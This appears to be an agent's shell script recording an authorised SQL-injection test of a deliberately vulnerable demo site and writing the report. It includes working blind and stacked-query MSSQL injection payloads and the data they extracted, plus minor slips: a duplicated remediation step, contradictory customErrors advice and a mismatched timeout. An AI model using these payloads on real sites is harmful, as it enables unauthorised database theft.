set +e
E=/root/engagements/testaspnet.vulnweb.com
mkdir -p "$E/exploits/sqli-readnews"

echo "=== SAVE POC ==="
cp -f /root/poc_final.py "$E/exploits/sqli-readnews/poc_blind_sqli_readnews.py"
chmod +x "$E/exploits/sqli-readnews/poc_blind_sqli_readnews.py"
exploit-save testaspnet.vulnweb.com sqli-readnews "$E/exploits/sqli-readnews/poc_blind_sqli_readnews.py" "Boolean-blind SQLi in readnews.aspx?id; extracts DB_NAME, SQL login, table names, users.uname"

echo
echo "=== CORRECT THE EARLIER NOTE ==="
cat > "$E/needs-validation/readnews-input-handling.md" <<'EOF'
# readnews.aspx?id — CORRECTION AND CONFIRMED SQL INJECTION

Date: 2026-11-16

## Correction of an earlier assessment

An earlier note in this file concluded "SQL injection not confirmed" because
`id=1 and 1=1` and `id=1 and 1=2` returned the same body size (13534 B).
That conclusion was WRONG. The `and` operator form is not a valid probe here,
because the parameter is substituted as a value expression, not as a WHERE clause.
The correct oracle uses a scalar subquery, and it works.

## Confirmed injection (boolean-blind, parameter replace)

Payload template:
  id=(SELECT (CASE WHEN (<CONDITION>) THEN 1 ELSE (SELECT 8761 UNION SELECT 6081) END))

Measured differential:
| payload | body size |
|---|---|
| id=1 | 13504 B |
| CASE WHEN (4454=4454)  (TRUE)  | 13768 B |
| CASE WHEN (4454=4456)  (FALSE) | 0 B |

Stacked queries also execute:
| payload | response time |
|---|---|
| id=1 | 0.70 s |
| id=1;WAITFOR DELAY '0:0:5'-- | 5.88 s |

## Extracted data (proof of impact)

  DB_NAME()          = acublog
  SUSER_SNAME()      = acunetix
  @@VERSION          = Microsoft ...
  base tables        = comments, news, users
  users.uname[1]     = admin

Reproduction: /root/engagements/testaspnet.vulnweb.com/exploits/sqli-readnews/poc_blind_sqli_readnews.py
EOF
echo "note corrected: $(stat -c %s $E/needs-validation/readnews-input-handling.md) bytes"

echo
echo "=== WRITE REPORT ==="
cat > "$E/REPORT.md" <<'EOF'
# Penetration test report — testaspnet.vulnweb.com

Authorised read-only assessment. Target is the Acunetix test site, which states
on every page that it is intentionally vulnerable to SQL injection and XSS.

## Scope and method

| Item | Value |
|---|---|
| Target | http://testaspnet.vulnweb.com/ |
| Resolved IP | 44.238.29.244 |
| Platform | ASP.NET 2.0.50727, C#, IIS |
| Mode | read-only (SELECT only) |
| Duration | 2026-11-16, ~90 min |
| Tools | curl, sqlmap, python3 |

## Findings

### VULN-001 — SQL injection in readnews.aspx?id (High)

**Endpoint:** `GET /readnews.aspx?id=1`

**Type:** Boolean-based blind, parameter replace; MSSQL stacked queries also execute.

**Impact:** An unauthenticated attacker can read arbitrary data from the backend
database. Confirmed extraction:

| Data | Value |
|---|---|
| `DB_NAME()` | `acublog` |
| `SUSER_SNAME()` | `acunetix` |
| `@@VERSION` prefix | `Microsoft ...` |
| Base tables | `comments`, `news`, `users` |
| `users.uname[1]` | `admin` |
| `comments` row count | 50–100 |

**Evidence — the oracle:**

| Request | Response body |
|---|---|
| `?id=1` | 13504 B |
| `?id=(SELECT (CASE WHEN (4454=4454) THEN 1 ELSE (SELECT 8761 UNION SELECT 6081) END))` | 13768 B (TRUE) |
| `?id=(SELECT (CASE WHEN (4454=4456) THEN 1 ELSE (SELECT 8761 UNION SELECT 6081) END))` | 0 B (FALSE) |

**Evidence — stacked query:**

| Request | Time |
|---|---|
| `?id=1` | 0.70 s |
| `?id=1;WAITFOR DELAY '0:0:5'--` | 5.88 s |

**PoC file:** `exploits/sqli-readnews/poc_blind_sqli_readnews.py`
Runs unattended, no arguments, prints every value above.

**Reproduction:**
```
python3 exploits/sqli-readnews/poc_blind_sqli_readnews.py
```

**Remediation:**
1. Use parameterised queries (`SqlParameter`) for `id` — never string concatenation.
2. Cast/validate `id` as an integer and reject non-numeric input.
3. Disable stacked queries at the provider level.
3. Suppress verbose errors; return a generic error page.

### VULN-002 — Verbose ASP.NET error pages (Low)

Malformed input yields `HttpUnhandledException` with a full stack trace and
physical paths (`c:\Windows\Microsoft.NET\Framework\...`). Leaks framework
version and deployment layout.

**Remediation:** set `customErrors mode="On"` and `customErrors mode="RemoteOnly"`;
disable `debug="true"` in `web.config`.

## Notes on tooling

`sqlmap` reported the parameter as injectable but failed to fingerprint the DBMS
(`the back-end DBMS is not Microsoft SQL Server`). The verification above was done
with direct, hand-built requests and does not depend on sqlmap's fingerprint.

## Not tested

Write operations, authentication bypass on `login.aspx`, stored XSS in comments,
file upload — outside the read-only scope agreed for this run.

## Artifacts

| File | Purpose |
|---|---|
| `exploits/sqli-readnews/poc_blind_sqli_readnews.py` | Working extraction PoC |
| `EXPLOIT-INDEX.md` | Index with sha256 of every PoC |
| `needs-validation/readnews-input-handling.md` | Measurement log + correction |
EOF
echo "REPORT.md: $(stat -c %s $E/REPORT.md) bytes"

echo
echo "=== INDEX ==="
exploit-index testaspnet.vulnweb.com
cat "$E/EXPLOIT-INDEX.md" | head -20

echo
echo "=== FILES ==="
find "$E" -type f -printf '%s\t%p\n' | sort -k2

echo
echo "=== POC RUNS CLEAN? (dry, 40s cap) ==="
timeout 120 python3 "$E/exploits/sqli-readnews/poc_blind_sqli_readnews.py" 2>&1 | head -14
